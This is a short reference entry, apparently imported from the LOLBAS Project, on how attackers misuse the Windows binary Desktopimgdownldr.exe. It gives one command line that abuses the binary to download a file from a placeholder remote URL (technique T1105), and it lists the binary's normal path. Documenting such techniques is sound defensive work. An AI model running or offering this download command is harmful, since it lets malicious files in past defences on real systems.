---
title: "Desktopimgdownldr.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download]
---
# Desktopimgdownldr.exe

Windows binary used to configure lockscreen/desktop image

## How attackers use it
- **Download** (T1105): Downloads the file and sets it as the computer's lockscreen
  `set "SYSTEMROOT=C:\Windows\Temp" && cmd /c desktopimgdownldr.exe /lockscreenurl:{REMOTEURL} /eventName:desktopimgdownldr`

## Normal locations
- `c:\windows\system32\desktopimgdownldr.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
